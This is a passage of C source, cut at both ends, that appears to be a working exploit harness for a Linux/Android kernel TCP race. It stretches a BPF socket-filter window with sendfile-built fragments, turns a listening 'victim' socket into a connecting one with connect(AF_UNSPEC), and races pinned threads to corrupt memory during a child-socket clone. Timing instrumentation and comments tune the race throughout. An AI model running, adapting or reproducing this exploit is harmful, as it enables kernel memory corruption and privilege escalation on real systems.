	*rmem = info[SK_MEMINFO_RMEM_ALLOC];
	*backlog = info[SK_MEMINFO_BACKLOG];
	return 0;
}

static void fill_pdata(unsigned char *pdata)
{
	unsigned int i;

	for (i = 0; i + 3 < p_payload; i += 4) {
		pdata[i] = 4;
		pdata[i + 1] = 0;
		pdata[i + 2] = 1;
		pdata[i + 3] = 0;
	}
	if (old_mss)
		for (i = 0; i < p_payload; i += old_mss)
			pdata[i] = 'P';
	pdata[0] = 'P';
	if (hot_mode == 13 || hot_mode == 14 || hot_mode == 15)
		pdata[0] = 0xA5;
	if (hot_mode == 5 || hot_mode == 9 || hot_mode == 10) {
		/* One outer netlink attribute whose length covers the
		 * whole payload: nla_find_nested() then scans every
		 * 4-byte child on each helper call.  Mode 10 uses a tiny
		 * outer length so only the first child is considered. */
		unsigned int l = hot_mode == 10 ? 8U : p_payload;
		pdata[0] = (unsigned char)(l & 0xff);
		pdata[1] = (unsigned char)((l >> 8) & 0xff);
	}
}

/* sendfile() splices page-cache pages through the socket's sendpage path,
 * so a payload built from several 4 KB pages becomes an skb with one
 * fragment per page (sendmsg would put the whole payload in one big
 * page_frag fragment).  A deep classic-BPF packet load then has to walk
 * every fragment in skb_copy_bits(), which is exactly the per-instruction
 * cost we need to stretch the filter window under optmem_max. */
static int prepare_sf_file(void)
{
	static unsigned char buf[65536];
	unsigned int i;
	int fd;

	fill_pdata(buf);
	for (i = p_payload; i < sizeof buf; i++)
		buf[i] = (unsigned char)(0x40 + (i & 0x3f));
	fd = open("/data/local/tmp/uar_payload.bin",
		  O_RDWR | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
	if (fd < 0)
		return errno;
	if (write(fd, buf, sizeof buf) != (ssize_t)sizeof buf) {
		int e = errno ? errno : EIO;
		close(fd);
		return e;
	}
	fsync(fd);
	if (lseek(fd, 0, SEEK_SET) < 0) {
		int e = errno;
		close(fd);
		return e;
	}
	sf_fd = fd;
	return 0;
}

static void *old_thread(void *opaque)
{
	struct old_arg *a = opaque;
	struct sockaddr_in6 addr;
	unsigned char pdata[65536];
	int err = pin_cpu(a->cpu);
	if (err) {
		atomic_store(&a->error, err);
		atomic_store(&a->ready, 1);
		atomic_store(&a->armed, 1);
		atomic_store(&a->done, 1);
		return NULL;
	}
	fill_pdata(pdata);
	memset(&addr, 0, sizeof addr);
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	addr.sin6_port = htons(a->port);
	a->fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (a->fd < 0)
		goto fail;
	if (set_opt(a->fd, IPPROTO_TCP, TCP_NODELAY, 1))
		goto fail;
	if (old_mss && set_opt(a->fd, IPPROTO_TCP, TCP_MAXSEG, (int)old_mss))
		goto fail;
	if (p_payload > 16384 &&
	    set_opt(a->fd, SOL_SOCKET, SO_SNDBUF, 8 * 1024 * 1024))
		goto fail;
	err = connect_until(a->fd, (struct sockaddr *)&addr, sizeof addr,
			    deadline_ms(CONNECT_TIMEOUT_MS));
	if (err)
		goto fail_err;
	atomic_store(&a->ready, 1);
	while (!atomic_load(&a->go)) {
		if (stopping() || atomic_load(&a->cancel))
			goto fail_cancel;
		relax_cpu();
	}
	if (atomic_load(&a->cancel))
		goto fail_cancel;
	atomic_store(&a->armed, 1);
	/* With the spinner enabled the old thread must yield CPU0 to it at
	 * preempt_enable() after the filter, so keep the old thread at the
	 * lowest CFS weight.  This does not slow its actual execution. */
	if (spin_hold_us)
		setpriority(PRIO_PROCESS, 0, 19);
	if (old_presleep_us) {
		struct timespec ts = {
			.tv_sec = old_presleep_us / 1000000U,
			.tv_nsec = (long)(old_presleep_us % 1000000U) * 1000L,
		};
		nanosleep(&ts, NULL);
	}
	{
		uint64_t t0 = mono_ns();
		a->t_send0 = t0;
		atomic_store(&a->sending, 1);
		if (sf_mode && !hop_opts_len) {
			off_t off = 0;
			ssize_t n = sendfile(a->fd, sf_fd, &off, p_payload);
			if (n <= 0)
				atomic_store(&a->error, n < 0 ? errno : EIO);
		} else if (hop_opts_len) {
			ssize_t n = send_with_extopts(a->fd, pdata, p_payload);
			if (n != (ssize_t)p_payload)
				atomic_store(&a->error, n < 0 ? errno : EIO);
		} else {
			/* The old socket can still be SYN_SENT when the race
			 * starts.  A one-shot send then returns EAGAIN before
			 * the simultaneous open completes and the round is
			 * lost.  Retry tightly so the P data is queued the
			 * instant the socket turns ESTABLISHED. */
			uint64_t dl = t0 + 1000000ULL;
			int se;

			a->send_retries = 0;
			for (;;) {
				se = send_once(a->fd, pdata, p_payload);
				if (se != EAGAIN)
					break;
				a->send_retries++;
				if (mono_ns() >= dl || stopping() ||
				    atomic_load(&a->cancel))
					break;
				relax_cpu();
			}
			if (se)
				atomic_store(&a->error, se);
		}
		a->send_ns = mono_ns() - t0;
		a->t_send1 = mono_ns();
		if (diag >= 2) {
			FILE *ff = fopen("/sys/devices/system/cpu/cpu0/cpufreq/scaling_cur_freq", "r");
			if (ff) {
				if (fscanf(ff, "%llu", (unsigned long long *)&a->freq_after) != 1)
					a->freq_after = 0;
				fclose(ff);
			}
		}
	}
	atomic_store(&a->done, 1);
	return NULL;
fail:
	err = errno ? errno : EIO;
fail_err:
	atomic_store(&a->error, err);
	atomic_store(&a->ready, 1);
	atomic_store(&a->armed, 1);
	atomic_store(&a->done, 1);
	return NULL;
fail_cancel:
	atomic_store(&a->error, ECANCELED);
	atomic_store(&a->armed, 1);
	atomic_store(&a->done, 1);
	atomic_store(&a->ready, 1);
	return NULL;
}

static void lane_init(struct lane *l, int fd, int cpu, bool sender,
		      const struct sockaddr_in6 *dst, struct old_arg *old)
{
	memset(l, 0, sizeof *l);
	l->fd = fd;
	l->child_fd = -1;
	l->cpu = cpu;
	l->sender = sender;
	l->destination = *dst;
	l->old = old;
	l->early_l = l->early_v = l->late_l = l->late_v = -1;
}

static void sample_v(struct lane *l, ssize_t sent, bool early)
{
	if (early)
		l->early_v = sent;
	else
		l->late_v = sent;
	if (sent != (ssize_t)OOO_LEN)
		return;
	l->v_done = true;
	l->v_early = early;
	l->t_v_done = mono_ns();
	l->l_before_v = l->l_done;
	l->peer_inflight_at_v = atomic_load(&l->old->done) == 0;
	l->peer_inflight_sampled = true;
}

static void *lane_thread(void *opaque)
{
	struct lane *l = opaque;
	unsigned char lost[LOST_LEN], vdata[OOO_LEN];
	int r;

	l->final_error = pin_cpu(l->cpu);
	if (l->final_error)
		goto out;
	memset(lost, 'L', sizeof lost);
	memset(vdata, 'V', sizeof vdata);
	atomic_store(&l->ready, 1);
	while (!atomic_load(&l->go)) {
		if (stopping() || atomic_load(&l->cancel)) {
			l->final_error = ECANCELED;
			goto out;
		}
		relax_cpu();
	}
	if (atomic_load(&l->cancel)) {
		l->final_error = ECANCELED;
		goto out;
	}
	while (!stopping() && mono_ns() < l->start_ns)
		relax_cpu();
	l->t_go_exit = mono_ns();
	l->t_conn0 = l->t_go_exit;
	if (l->sender && l->listen) {
		struct pollfd pfd = { .fd = l->fd, .events = POLLIN };
		uint64_t now = mono_ns();
		int timeout, pr;

		if (stopping() || now >= l->deadline_ns) {
			l->final_error = ETIMEDOUT;
			goto out;
		}
		timeout = (int)((l->deadline_ns - now + 999999ULL) / 1000000ULL);
		if (timeout < 1)
			timeout = 1;
		pr = poll(&pfd, 1, timeout);
		l->t_conn1 = mono_ns();
		if (pr <= 0) {
			l->final_error = pr == 0 ? ETIMEDOUT : errno;
			goto out;
		}
		l->child_fd = accept4(l->fd, NULL, NULL,
				      SOCK_NONBLOCK | SOCK_CLOEXEC);
		l->t_est = mono_ns();
		if (l->child_fd < 0) {
			l->final_error = errno;
			goto out;
		}
		if (diag) {
			struct tcp_info ti;
			socklen_t tlen = sizeof ti;
			memset(&ti, 0, sizeof ti);
			if (getsockopt(l->child_fd, IPPROTO_TCP, TCP_INFO,
				       &ti, &tlen) == 0)
				fprintf(stderr,
					"  q-accept child=%d st=%u retr=%u rto=%u us=%u poll_us=%.1f acc_us=%.1f\n",
					l->child_fd, ti.tcpi_state,
					ti.tcpi_total_retrans, ti.tcpi_rto,
					ti.tcpi_rcv_space,
					(double)(l->t_conn1 - l->old->t_send0) / 1000.0,
					(double)(l->t_est - l->old->t_send0) / 1000.0);
		}
		l->early_l = send(l->child_fd, lost, sizeof lost,
				  MSG_DONTWAIT | MSG_NOSIGNAL);
		l->l_done = l->early_l == (ssize_t)sizeof lost;
		l->t_v0 = mono_ns();
		sample_v(l, send(l->child_fd, vdata, sizeof vdata,
				 MSG_DONTWAIT | MSG_NOSIGNAL), true);
		l->t_v1 = mono_ns();
		if (!l->l_done || !l->v_done)
			l->final_error = errno ? errno : EIO;
		goto out;
	}
	for (;;) {
		r = connect(l->fd, (struct sockaddr *)&l->destination,
			    sizeof l->destination);
		l->t_conn1 = mono_ns();
		l->first_connect_errno = r == 0 ? 0 : errno;
		if (r == 0 || !lane_prestart ||
		    l->first_connect_errno != EINVAL)
			break;
		/* Prestarted lanes enter connect() while the target socket
		 * is still a listener; the morph is about to turn it into a
		 * reusable socket.  Retry until the role change wins. */
		if (stopping() || mono_ns() >= l->deadline_ns) {
			l->final_error = ETIMEDOUT;
			goto out;
		}
		relax_cpu();
	}
	if (r != 0 && l->first_connect_errno != EINPROGRESS &&
	    l->first_connect_errno != EALREADY &&
	    l->first_connect_errno != EINTR &&
	    l->first_connect_errno != EISCONN) {
		l->final_error = l->first_connect_errno;
		goto out;
	}
	if (l->sender) {
		/* Queue L and V before the non-blocking connect completes,
		 * exactly like the public PoC.  In SYN_SENT the data sits in
		 * the write queue and is pushed the instant the simultaneous
		 * open reaches ESTABLISHED, so no accept wakeup is on the
		 * critical path.  If the queueing failed, the late path below
		 * retries after connect_until().  When the prestage already
		 * queued the data, do not send it a second time. */
		if (!(l->pre_data && l->l_done)) {
			if (early_retry_us) {
				uint64_t dl = mono_ns() +
					(uint64_t)early_retry_us * 1000ULL;
				for (;;) {
					ssize_t n = send(l->fd, lost, sizeof lost,
							 MSG_DONTWAIT | MSG_NOSIGNAL);
					l->early_l = n;
					if (n == (ssize_t)sizeof lost) {
						l->l_done = true;
						break;
					}
					if ((errno != EAGAIN && errno != EWOULDBLOCK) ||
					    mono_ns() >= dl || stopping() ||
					    atomic_load(&l->cancel))
						break;
					relax_cpu();
				}
			} else {
				l->early_l = send(l->fd, lost, sizeof lost,
						  MSG_DONTWAIT | MSG_NOSIGNAL);
				l->l_done = l->early_l == (ssize_t)sizeof lost;
			}
		}
		l->t_v0 = mono_ns();
		if (!(l->pre_data && l->v_done)) {
			if (early_retry_us) {
				uint64_t dl = mono_ns() +
					(uint64_t)early_retry_us * 1000ULL;
				int first_err = 0;

				for (;;) {
					ssize_t ev = send(l->fd, vdata, sizeof vdata,
							  MSG_DONTWAIT | MSG_NOSIGNAL);
					if (ev < 0 && !first_err)
						first_err = errno;
					sample_v(l, ev, true);
					if (l->v_done)
						break;
					if ((errno != EAGAIN && errno != EWOULDBLOCK) ||
					    mono_ns() >= dl || stopping() ||
					    atomic_load(&l->cancel))
						break;
					relax_cpu();
				}
				l->early_errno = first_err;
			} else {
				ssize_t ev = send(l->fd, vdata, sizeof vdata,
						  MSG_DONTWAIT | MSG_NOSIGNAL);
				l->early_errno = ev < 0 ? errno : 0;
				sample_v(l, ev, true);
			}
		}
		l->t_v1 = mono_ns();
		if (diag >= 2 && l->early_errno) {
			unsigned int st = 0, oo = 0;

			if (!read_state_ooo(l->fd, &st, &oo))
				l->early_state = st;
		}
	}
	l->final_error = connect_until(l->fd,
				       (struct sockaddr *)&l->destination,
				       sizeof l->destination, l->deadline_ns);
	l->t_est = mono_ns();
	if (l->final_error)
		goto out;
	if (l->sender && !l->l_done) {
		l->t_late0 = mono_ns();
		l->late_l = send(l->fd, lost, sizeof lost,
				 MSG_DONTWAIT | MSG_NOSIGNAL);
		l->t_late1 = mono_ns();
		l->l_done = l->late_l == (ssize_t)sizeof lost;
	}
	if (l->sender && l->l_done && !l->v_done) {
		l->t_lv0 = mono_ns();
		sample_v(l, send(l->fd, vdata, sizeof vdata,
				 MSG_DONTWAIT | MSG_NOSIGNAL), false);
	}
	if (l->sender && l->v_done && !l->v_early && extra_v) {
		l->t_extra0 = mono_ns();
		l->extra_n = send(l->fd, vdata, sizeof vdata,
				  MSG_DONTWAIT | MSG_NOSIGNAL);
		l->t_extra1 = mono_ns();
	}
	if (l->sender && (!l->l_done || !l->v_done))
		l->final_error = errno ? errno : EIO;
out:
	atomic_store(&l->ready, 1);
	atomic_store(&l->done, 1);
	return NULL;
}

static bool wait_one(atomic_int *a, uint64_t deadline)
{
	while (!atomic_load(a)) {
		if (stopping() || mono_ns() >= deadline)
			return false;
		relax_cpu();
	}
	return true;
}

static bool wait2(atomic_int *a, atomic_int *b, uint64_t deadline)
{
	while (!atomic_load(a) || !atomic_load(b)) {
		if (stopping() || mono_ns() >= deadline)
			return false;
		relax_cpu();
	}
	return true;
}

/* Lock-free observers for the victim socket.  Both TCP_INFO and
 * SO_MEMINFO read the socket without taking sk_lock, so this thread can
 * timestamp when V is charged to the parent and when a successful child
 * purge drops the charge back to zero without perturbing the race. */
struct spy_arg {
	int fd;
	int cpu;
	atomic_int ready, go, cancel, done;
	struct old_arg *old;
	uint64_t start_ns, end_ns;
	uint64_t t_rmem, t_ooo, t_zero, t_bl;
	unsigned int max_rmem;
	int err;
};

static void *spy_thread(void *opaque)
{
	struct spy_arg *s = opaque;

	s->err = pin_cpu(s->cpu);
	if (s->err)
		goto out;
	atomic_store(&s->ready, 1);
	while (!atomic_load(&s->go)) {
		if (stopping() || atomic_load(&s->cancel)) {
			s->err = ECANCELED;
			goto out;
		}
		relax_cpu();
	}
	while (!atomic_load(&s->cancel) && !stopping() &&
	       (!s->end_ns || mono_ns() < s->end_ns)) {
		unsigned int rm = 0, bl = 0, st = 0, oo = 0;
		uint64_t now;

		if (!read_mem(s->fd, &rm, &bl)) {
			now = mono_ns();
			if (rm && !s->t_rmem)
				s->t_rmem = now;
			if (bl && !s->t_bl)
				s->t_bl = now;
			if (rm > s->max_rmem)
				s->max_rmem = rm;
			if (s->t_rmem && !rm && !s->t_zero)
				s->t_zero = now;
		}
		if (spy_ooo && !read_state_ooo(s->fd, &st, &oo) && oo && !s->t_ooo)
			s->t_ooo = mono_ns();
	}
out:
	atomic_store(&s->done, 1);
	return NULL;
}

static void *spin_thread(void *opaque)
{
	struct spin_arg *s = opaque;
	char c;

	s->err = pin_cpu(s->cpu);
	if (s->err) {
		atomic_store(&s->ready, 1);
		atomic_store(&s->done, 1);
		return NULL;
	}
	atomic_store(&s->ready, 1);
	for (;;) {
		ssize_t n = read(s->fd, &c, 1);

		if (n == 1)
			break;
		if (n < 0 && errno == EINTR && !stopping())
			continue;
		goto out;
	}
	s->t_start = mono_ns();
	busy_wait_us(s->hold_us);
	s->t_end = mono_ns();
out:
	atomic_store(&s->done, 1);
	return NULL;
}

static int run_round(const struct sock_filter *filter, unsigned int attempt,
		     int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
		     struct round_result *out)
{
	struct sockaddr_in6 vaddr, qaddr;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	struct old_arg old;
	struct lane vl, ql;
	struct spy_arg spy;
	struct spin_arg sp;
	pthread_t ot, vt, qt, spt, spt_spin;
	int spfd[2] = { -1, -1 };
	uint16_t vport = (uint16_t)(port_base + (attempt % 1000U));
	uint16_t qport = (uint16_t)(port_base + PORT_GAP + (attempt % 1000U));
	unsigned int ooo = 0, ooo_after = 0, rmem = UINT_MAX, backlog = UINT_MAX;
	uint64_t ooo_at = 0, est_at = 0;
	uint64_t q_unacked_at = 0, q_acked_at = 0, rmem_at = 0;
	uint64_t deadline;
	int vfd = -1, qfd = -1, q_out = -1, err = 0, info_err = 0, post_err = 0, mem_err = 0;
	bool started_o = false, started_v = false, started_q = false;
	bool started_spy = false, joined_spy = false;
	bool started_spin = false, joined_spin = false, spin_woken = false;
	bool joined_o = false, joined_v = false, joined_q = false;
	bool morphed = false, gate;
	bool prestage = prestage_q && !self_lane;
	bool pre_queued = false;
	ssize_t pre_l = -1, pre_v = -1;
	struct sock_filter *rfilter;
	unsigned int rflen;
	struct lane *pl;

	(void)filter;
	memset(out, 0, sizeof *out);
	out->victim_fd = out->q_fd = out->old_fd = -1;
	if (pin_cpu(morph_cpu))
		return EINVAL;
	/* Build the round's filter with q's port baked into the
	 * SYN-drop prelude.  The listener carries this single program
	 * from creation, so no second attach is ever needed. */
	drop_syn_sport = prestage ? qport : 0;
	rfilter = build_filter();
	drop_syn_sport = 0;
	if (!rfilter)
		return ENOMEM;
	rflen = filter_len;
	vfd = make_victim(rfilter, rflen, vport, &vaddr);
	free(rfilter);
	if (vfd < 0) {
		fprintf(stderr, "[%u] make_victim failed: %s\n", attempt,
			strerror(-vfd));
		return -vfd;
	}
	if (!self_lane) {
		qfd = make_q(qport, &qaddr);
		if (qfd < 0) {
			fprintf(stderr, "[%u] make_q failed: %s\n", attempt,
				strerror(-qfd));
			close(vfd);
			return -qfd;
		}
		q_out = qfd;
	}
	if (prestage) {
		uint64_t ps0 = mono_ns();
		unsigned int qst = 0, qoo = 0;
		int qe, cr;

		cr = connect(qfd, (struct sockaddr *)&vaddr, sizeof vaddr);
		if (cr != 0 && errno != EINPROGRESS) {
			err = errno;
			goto done;
		}
		/* The listener has carried the full hot filter since
		 * creation; its prelude drops only q's bare SYN.  Wait for
		 * loopback/softirq to run it so q really is parked in
		 * SYN_SENT before the race starts. */
		busy_wait_us(prestage_settle_us);
		qe = read_state_ooo(qfd, &qst, &qoo);
		if (diag)
			fprintf(stderr,
				"  prestage qstate=%u e=%d settle_us=%.1f\n",
				qst, qe,
				(double)(mono_ns() - ps0) / 1000.0);
		if (!qe && qst != 2) {
			/* q already completed a handshake, so the SYN was
			 * not dropped and the 4-tuple is taken.  Racing it
			 * would only pollute the listener. */
			fprintf(stderr,
				"  prestage failed: qstate=%u (want SYN_SENT)\n",
				qst);
			err = EBUSY;
			goto done;
		}
		if (prestage_data) {
			unsigned char lost[LOST_LEN], vdata[OOO_LEN];

			memset(lost, 'L', sizeof lost);
			memset(vdata, 'V', sizeof vdata);
			pre_l = send(qfd, lost, sizeof lost,
				     MSG_DONTWAIT | MSG_NOSIGNAL);
			pre_v = send(qfd, vdata, sizeof vdata,
				     MSG_DONTWAIT | MSG_NOSIGNAL);
			pre_queued = true;
			if (diag)
				fprintf(stderr,
					"  prestage data l=%zd/%u v=%zd/%u e=%d\n",
					pre_l, LOST_LEN, pre_v, OOO_LEN, errno);
		}
	}
	memset(&old, 0, sizeof old);
	old.port = ntohs(vaddr.sin6_port);
	old.cpu = old_cpu;
	old.fd = -1;
	memset(&ql, 0, sizeof ql);
	ql.fd = ql.child_fd = -1;
	if (self_lane)
		lane_init(&vl, vfd, v_cpu, true, &vaddr, &old);
	else
		lane_init(&vl, vfd, v_cpu, false, &qaddr, &old);
	if (!self_lane) {
		lane_init(&ql, qfd, q_cpu, true, &vaddr, &old);
		ql.listen = q_listen != 0;
		if (pre_queued && !ql.listen) {
			ql.pre_data = true;
			ql.early_l = pre_l;
			ql.early_v = pre_v;
			ql.l_done = pre_l == (ssize_t)LOST_LEN;
			if (pre_v == (ssize_t)OOO_LEN) {
				ql.v_done = true;
				ql.l_before_v = ql.l_done;
			}
		}
	}
	memset(&spy, 0, sizeof spy);
	spy.fd = vfd;
	spy.cpu = spy_cpu;
	spy.old = &old;
	if (spy_v) {
		if (pthread_create(&spt, NULL, spy_thread, &spy)) {
			if (qfd >= 0) close(qfd);
			close(vfd); return EAGAIN;
		}
		started_spy = true;
	}
	memset(&sp, 0, sizeof sp);
	sp.cpu = old_cpu;
	sp.hold_us = spin_hold_us;
	sp.fd = -1;
	if (spin_hold_us) {
		if (pipe(spfd) != 0) {
			if (qfd >= 0) close(qfd);
			close(vfd); return errno;
		}
		sp.fd = spfd[0];
		if (pthread_create(&spt_spin, NULL, spin_thread, &sp)) {
			if (qfd >= 0) close(qfd);
			close(vfd); return EAGAIN;
		}
		started_spin = true;
	}
	if (pthread_create(&vt, NULL, lane_thread, &vl)) {
		if (qfd >= 0) close(qfd);
		close(vfd); return EAGAIN;
	}
	started_v = true;
	if (!self_lane) {
		if (pthread_create(&qt, NULL, lane_thread, &ql)) {
			atomic_store(&vl.cancel, 1);
			pthread_join(vt, NULL);
			close(vfd); close(qfd); return EAGAIN;
		}
		started_q = true;
	}
	if (!wait_one(&vl.ready, deadline_ms(BARRIER_TIMEOUT_MS)) ||
	    (!self_lane &&
	     !wait_one(&ql.ready, deadline_ms(BARRIER_TIMEOUT_MS))) ||
	    (spy_v && !wait_one(&spy.ready, deadline_ms(BARRIER_TIMEOUT_MS))) ||
	    (started_spin && !wait_one(&sp.ready, deadline_ms(BARRIER_TIMEOUT_MS)))) {
		err = ETIMEDOUT;
		goto done;
	}
	if (pthread_create(&ot, NULL, old_thread, &old)) {
		err = EAGAIN;
		goto done;
	}
	started_o = true;
	if (!wait_one(&old.ready, deadline_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load(&old.error)) {
		err = atomic_load(&old.error) ? atomic_load(&old.error) : ETIMEDOUT;
		goto done;
	}
	if ((err = atomic_load(&old.error)))
		goto done;
	atomic_store(&old.go, 1);
	{
		uint64_t dl = deadline_ms(BARRIER_TIMEOUT_MS);
		while (!atomic_load(&old.armed)) {
			if (stopping() || mono_ns() >= dl) {
				err = ETIMEDOUT;
				goto done;
			}
			relax_cpu();
		}
		if (old_presleep_us) {
			/* Wait for the cold send to actually begin, so the
			 * morph lands inside the (now much longer) filter. */
			while (!atomic_load(&old.sending)) {
				if (atomic_load(&old.done)) {
					err = atomic_load(&old.error);
					if (!err)
						err = EIO;
					goto done;
				}
				if (stopping() || mono_ns() >= dl) {
					err = ETIMEDOUT;
					goto done;
				}
				relax_cpu();
			}
		}
	}
	/* The socket still carries rskq_defer_accept from its listener
	 * incarnation.  In tcp_rcv_synsent_state_process() that makes the
	 * kernel delay the final handshake ACK of the soon-to-be-started
	 * lane by TCP_DELACK_MAX (200 ms), which wrecks the race.  The
	 * handshake request we care about is already parked in
	 * NEW_SYN_RECV and its bare ACK was already dropped, so clearing
	 * the flag here cannot create an early child; it only keeps the
	 * setsockopt off the morph->lane critical path.
	 */
	if (spy_v) {
		spy.end_ns = mono_ns() + 2000000ULL;
		atomic_store(&spy.go, 1);
	}
	if (set_opt(vfd, IPPROTO_TCP, TCP_DEFER_ACCEPT, 0)) {
		err = EIO;
		goto done;
	}
	busy_wait_us(race_delay_us);
	if (lane_prestart) {
		/* Put the lane inside connect() first.  It will bump into
		 * the listener state (EINVAL), retry, and then block on the
		 * socket lock held by tcp_disconnect().  When the morph
		 * releases that lock the connect continues immediately,
		 * removing syscall entry and wakeup from the post-morph
		 * critical path. */
		uint64_t pstart = mono_ns() + (uint64_t)prestart_delay_us * 1000ULL;
		deadline = deadline_ms(CONNECT_TIMEOUT_MS);
		vl.start_ns = pstart;
		vl.deadline_ns = deadline;
		if (!self_lane) {
			ql.start_ns = pstart;
			ql.deadline_ns = deadline;
		}
		atomic_store(&vl.go, 1);
		if (!self_lane)
			atomic_store(&ql.go, 1);
	}
	{
		uint64_t m0 = mono_ns();
		int mr = connect(vfd, &unspec, sizeof unspec);
		uint64_t m1 = mono_ns();
		if (mr != 0) {
			err = errno;
			goto done;
		}
		out->morph_ns = m1 - m0;
		out->morph_delta_ns = m0 - old.t_send0;
	}
	morphed = true;
	if (started_spin && !spin_woken) {
		char c = 'x';

		sp.t_wake = mono_ns();
		if (write(spfd[1], &c, 1) == 1)
			spin_woken = true;
	}
	if (!lane_prestart) {
		/* The lane threads are already spinning on `go`; release
		 * them the instant the morph returns.  Any start delay here
		 * only widens the filter->V gap we are trying to close. */
		uint64_t start = mono_ns();		deadline = deadline_ms(CONNECT_TIMEOUT_MS);
		vl.start_ns = start;
		vl.deadline_ns = deadline;
		if (!self_lane) {
			ql.start_ns = start + q_skew_ns;
			ql.deadline_ns = deadline;
		}
		atomic_store(&vl.go, 1);
		if (!self_lane)
			atomic_store(&ql.go, 1);
	}
	if (diag >= 2) {
		unsigned int st = 0, oo2 = 0, rm2 = 0, bl2 = 0;
		int e1 = read_state_ooo(vfd, &st, &oo2);
		int e2 = read_mem(vfd, &rm2, &bl2);
		fprintf(stderr,
			"  morph-diag state=%u e1=%d ooo=%u e2=%d rmem=%u backlog=%u\n",
			st, e1, oo2, e2, rm2, bl2);
	}
	{
		/* Timestamp when the old client sees the RST that the cloned
		 * child sends when inet_child_forget() disconnects it.  In the
		 * "morph before clone" case this poll wakes at the clone, so
		 * err_wake - morph return is the remaining filter window.
		 *
		 * While waiting, sample TCP_INFO from the morph thread so
		 * ooo_at records when the parent's out-of-order counter
		 * actually changed.  Any ooo observed before err_wake was
		 * present when tcp_check_req copied the RB tree; seeing it
		 * only after err_wake means the clone lost the race. */
		struct pollfd epfd = {
			.fd = old.fd,
			.events = POLLERR | POLLIN | POLLHUP,
		};
		uint64_t dl = mono_ns() + 500000000ULL;
		uint64_t lanes_done_at = 0;
		out->err_poll_ns = mono_ns();
		while (diag >= 2 && !stopping() && mono_ns() < dl) {
			struct tcp_info ti;
			socklen_t tlen = sizeof ti;
			uint64_t now;

			if (!out->err_wake_ns && poll(&epfd, 1, 0) > 0) {
				out->err_events = epfd.revents;
				out->err_wake_ns = mono_ns();
			}
			memset(&ti, 0, sizeof ti);
			if (getsockopt(vfd, IPPROTO_TCP, TCP_INFO,
				       &ti, &tlen) == 0) {
				now = mono_ns();
				if (!ooo_at && ti.tcpi_rcv_ooopack)
					ooo_at = now;
				if (!est_at && ti.tcpi_state == TCP_ESTABLISHED)
					est_at = now;
			}
			if (diag >= 3 && qfd >= 0) {
				struct tcp_info qti;
				socklen_t qlen = sizeof qti;

				memset(&qti, 0, sizeof qti);
				if (getsockopt(qfd, IPPROTO_TCP, TCP_INFO,
					       &qti, &qlen) == 0) {
					now = mono_ns();
					if (!q_unacked_at && qti.tcpi_unacked)
						q_unacked_at = now;
					if (!q_acked_at && qti.tcpi_bytes_acked)
						q_acked_at = now;
				}
				if (!rmem_at) {
					unsigned int rm = 0, bl = 0;
					if (read_mem(vfd, &rm, &bl) == 0 && rm)
						rmem_at = mono_ns();
				}
			}
			if (!lanes_done_at && atomic_load(&vl.done) &&
			    (self_lane || atomic_load(&ql.done)))
				lanes_done_at = mono_ns();
			if (lanes_done_at &&
			    (ooo_at || mono_ns() - lanes_done_at > 20000000ULL))
				break;
			relax_cpu();
		}
		if (diag >= 3 && old.t_send0) {
			struct lane *ol = self_lane ? &vl : &ql;

			fprintf(stderr,
				"  obs3 q_unacked=%.1f q_acked=%.1f rmem_at=%.1f q_v0=%.1f q_v1=%.1f\n",
				q_unacked_at ? (double)(q_unacked_at - old.t_send0) / 1000.0 : -1.0,
				q_acked_at ? (double)(q_acked_at - old.t_send0) / 1000.0 : -1.0,
				rmem_at ? (double)(rmem_at - old.t_send0) / 1000.0 : -1.0,
				(double)(ol->t_v0 - old.t_send0) / 1000.0,
				(double)(ol->t_v1 - old.t_send0) / 1000.0);
		}
		if (!out->err_wake_ns) {
			int epr;
			epfd.revents = 0;
			epr = poll(&epfd, 1, 200);
			if (epr > 0) {
				out->err_events = epfd.revents;
				out->err_wake_ns = mono_ns();
			}
		}
	}
	{
		uint64_t dl = deadline_ms(CONNECT_TIMEOUT_MS + 200);
		if (!wait_one(&vl.done, dl) ||
		    (!self_lane && !wait_one(&ql.done, dl))) {
			atomic_store(&vl.cancel, 1);
			atomic_store(&ql.cancel, 1);
		}
	}
	pthread_join(vt, NULL); started_v = false; joined_v = true;
	if (started_q) {
		pthread_join(qt, NULL); started_q = false; joined_q = true;
	}
	if (!self_lane && ql.child_fd >= 0) {
		q_out = ql.child_fd;
		close(qfd);
		qfd = -1;
	}
	pl = self_lane ? &vl : &ql;
	if (diag)
		fprintf(stderr,
			"  q-diag conn0=%.1f conn1=%.1f est=%.1f | v conn0=%.1f conn1=%.1f est=%.1f v1=%.1f\n",
			(double)(ql.t_conn0 - old.t_send0) / 1000.0,
			(double)(ql.t_conn1 - old.t_send0) / 1000.0,
			(double)(ql.t_est - old.t_send0) / 1000.0,
			(double)(vl.t_conn0 - old.t_send0) / 1000.0,
			(double)(vl.t_conn1 - old.t_send0) / 1000.0,
			(double)(vl.t_est - old.t_send0) / 1000.0,
			(double)(vl.t_v1 - old.t_send0) / 1000.0);
	if (diag && old.t_send0)
		fprintf(stderr,
			"  lane-q early=%zd/%zd eerr=%d estate=%u late=%zd/%zd est=%.1f v0=%.1f v1=%.1f late0=%.1f late1=%.1f lv0=%.1f vdone_at=%.1f v_early=%d\n",
			ql.early_l, ql.early_v, ql.early_errno, ql.early_state,
			ql.late_l, ql.late_v,
			pl->t_est ? (double)(pl->t_est - old.t_send0) / 1000.0 : -1.0,
			pl->t_v0 ? (double)(pl->t_v0 - old.t_send0) / 1000.0 : -1.0,
			pl->t_v1 ? (double)(pl->t_v1 - old.t_send0) / 1000.0 : -1.0,
			pl->t_late0 ? (double)(pl->t_late0 - old.t_send0) / 1000.0 : -1.0,
			pl->t_late1 ? (double)(pl->t_late1 - old.t_send0) / 1000.0 : -1.0,
			pl->t_lv0 ? (double)(pl->t_lv0 - old.t_send0) / 1000.0 : -1.0,
			pl->t_v_done ? (double)(pl->t_v_done - old.t_send0) / 1000.0 : -1.0,
			(int)pl->v_early);
	if (diag && old.t_send0 && extra_v)
		fprintf(stderr,
			"  lane-extra n=%zd at=%.1f us=%.1f\n",
			pl->extra_n,
			pl->t_extra0 ? (double)(pl->t_extra0 - old.t_send0) / 1000.0 : -1.0,
